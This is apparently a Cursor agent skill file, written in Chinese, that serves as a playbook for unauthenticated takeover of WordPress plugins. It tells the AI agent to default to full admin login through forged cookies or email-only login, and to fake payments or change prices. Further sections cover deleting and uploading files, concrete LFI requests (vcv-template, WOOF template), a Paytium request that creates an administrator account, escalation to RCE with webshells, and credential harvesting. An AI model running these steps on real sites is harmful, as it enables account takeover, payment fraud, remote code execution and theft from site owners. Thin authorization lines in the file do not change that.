---
name: wordpress-plugin-unauth-takeover
aliases: ["ussync弱密钥伪造登录", "6storage只填邮箱就登进去", "预约插件没登录改已付", "wp插件不用账号接管后台"]
description: >-
 授权目标上 WordPress 插件未认证接管/假付：CVE-2026-15341 User Session Synchronizer
 弱 AES 种 cookie、CVE-2026-15303 6Storage 按邮箱登录、CVE-2026-14484 RapiSafe
 删文件、CVE-2026-15965 MaxUpload 未认证上传、CVE-2026-8840/12128 预约已付与改价。
 用户提到 ussync、6storage、RapiSafe、MaxUpload、booking calendar 未授权改已付、
 Pinpoint price_total、WP 插件 ATO、2026-08-15 CVE 日报时使用。
 广谱 1day 走 1day-nuclei-kit；入库走 cve-daily-intel；易支付 notify 仍走假支付专卡。
 已落地 WP 马（wp-includes 下 11 位随机 php / 最新shell目录）走 WordPress高熵PHP马落点狩猎，不把情报域名扩进 scope。
---

# WordPress 插件未授权接管 / 假付（Cursor Skill）

## 何时用

- WP 站且 `nday_route` hit `wp-plugin-unauth-20260815`
- 用户点名 CVE-2026-15341 / 15303 / 14484 / 15965 / 8840 / 12128
- 插件目录出现 user-session-synchronizer、6storage-rentals、rapisafe-multi-file-cf7、maxupload-upload-larger-files-easily、booking-calendar、booking-system

## 真源（按序）

1. `docs/playbooks/WordPress插件未授权接管与假付手法.md`
2. `tools/ops/wp_plugin_unauth_probe.py`
3. `tools/1day-kit/custom-templates/wordpress-plugin-unauth-20260815.yaml`
4. `docs/playbooks/CVE日报-2026-08-15.md`
5. 假付主卡仍可能并行：`payment-callback-forgery`

## 强制步骤

1. 目标在 `config/scope*.json`。
2. 授权内默认打到 **L2**（枚用户 → 种 cookie → `/wp-admin/`），不要停在 readme：
 ```bash
 python3 tools/ops/nday_route.py -u <URL> --case <案卷>
 python3 tools/ops/wp_plugin_unauth_probe.py -u <URL> --case <案卷>
 ```
3. 按命中补刀（同样直接跑）：
 - 指定邮箱：`--email admin@站 --email 其它@站`
 - 假付：`--reservation <预约id>` 或 `--price 0.01`
 - 删文件：`--delete <路径>`
 - 上传：`--upload <本地文件>`
4. 证据：`测绘/1day/wp_plugin_unauth.json`。进后台后走对象矩阵。
5. **仍不动**：改原超管密码。

## 成功口径

| 级别 | 口径 |
|------|------|
| L1 | readme 命中且版本在影响区间 |
| L2 | 已登录 `/wp-admin/` **或** 预约已付/改价成立 |
| L3 | 指定路径删除成功或指定文件上传成功 |

## 不要做

- 未授权扫 WP 全网
- 改原超管密
- 命中后只报 CVE 编号 / 只跑 nuclei 结案

## 衔接

- 假支付 notify → `payment-callback-forgery`
- 进 WP 后台 → `object-matrix-authz`
- 情报入库 → `cve-daily-intel`
- JetEngine `jet-engine` / CVE-2026-66613 → `jetengine-unauth-rce`（只读 readme，不混本卡 ATO）


---

## 外部库增量（2026-10-11 分享包）

## 2026-09-25 窗（CVE-2026-12227 visualcomposer / CVE-2026-18467 Paytium）

> 情报 `docs/intel/cve-daily/2026-09-25.json` · 日报 `CVE日报-2026-09-25.md`
> 手法全文见 `docs/playbooks/WordPress插件未授权接管与假付手法.md` §3b
> 根因靠**补丁差分**：visualcomposer 45.16.0↔45.16.3、paytium 5.0.3↔5.0.4

| 档 | CVE | 动作 | 成功证据 |
|----|-----|------|----------|
| L1 | 12227 | `visualcomposer/readme.txt` Stable tag ≤ 45.16.0 | 版本在影响区间 |
| L2 | 12227 | `GET /?vcv-template=<绝对路径>&vcv-template-type=vc-custom-layout` | 被包含文件内容回显（LFI） |
| L3 | 12227 | 能落「含 PHP 的安全性文件」+ 同参数包含 | 执行回显；**先问再传马** |
| L1 | 18467 | `paytium/readme.txt` Stable tag ≤ 5.0.3 | 版本在影响区间 |
| L3 | 18467 | 公开表单页取 nonce → POST 带 `pt_form_field[pt-user-role]=administrator` | 新建号是管理员（事后删测试号回滚） |

```bash
python3 tools/ops/wp_plugin_20260925_probe.py -u <URL> --case <案卷>
python3 tools/ops/wp_plugin_20260925_probe.py -u <URL> --check vc --case <案卷>   # 只读 LFI oracle
```

- **12227 根因**：`PageTemplatesController::viewPageTemplate()` 挂 WP `template_include`（优先级 11），
  **未认证**读 `vcv-template` / `vcv-template-type`；`validate_file()` 只拦 `..` **路径段** →
  绝对路径直接进 `include`（CWE-98）。所以**能落任何含 PHP 的文件**（图片马/日志投毒）就能升到执行。
  同批还修了 `Modules/Editors/DataAjax/Controller.php` 的 `accessCheck` **类型混淆授权绕过**（`is_array`→`is_object`）。
- **18467 根因**：`pt_cf_checkout_meta()`（挂 `pt_meta_values`）把 `$_POST['pt_form_field'][*]` **全量抄进订单 meta**
  → 覆盖 `pt-user-role`；5.0.4 两层修复（`pt_set_signed_user_role_meta()` PHP_INT_MAX 优先级 unset + 使用点 `wp_hash` 复验 + `paytium_are_roles_assignable()`）。
- 红线沿用本卡：**不改原超管密码**；L3 只在授权内做并回滚（删测试号）；readme 命中不许结案。

## WOOF 未认证 LFI（CVE-2025-1661）—— 入口在本卡，打穿走 `lfi-rfi-exploit`

插件 `woocommerce-products-filter`（WOOF）≤1.3.6.5：未认证 LFI→RCE（CVSS 9.8）。

```
POST /wp-admin/admin-ajax.php
  action=woof_text_search
  &woof_text_search_nonce=<N>
  &value=test
  &template=<PATH>        # 存在即走 include；非 .php 打印内容，.php 直接执行，都不补后缀
```

**三态判定（必做，别把「不可达」当「洞不在」）**：

| 响应 | 含义 |
|---|---|
| `400` + body `0` | 动作未注册（by_text 扩展未启用）→ 不可达 |
| `200` + body `Stop!` | 动作已注册、缺有效 nonce → 只差 nonce |
| `200` + JSON `options` 数组 | nonce 有效 → LFI 成立 |

**未认证取 nonce**：`wp_create_nonce()` 会印进渲染了筛选框的公开页（`/shop/`、`/contact-us/`、`/`），
正则抓 `text_search_nonce` 附近 10 位十六进制；WP 惯例有效 12–24h、可复用一整天。
只在模板容器渲染、没渲染文本筛选框的站 **全站 0 nonce ⇒ 不可达**（实测 2 台如此）。

**拿到 LFI 后的升级与收割全部在 `lfi-rfi-exploit` §5**：
`session.upload_progress` 毒化把「只能读文件」变成 www-data RCE（含慢速滴流/幂等/落盘回读纪律），
落地后多站代管机一条命令收割 db 凭据 → `server-getshell-playbook`。
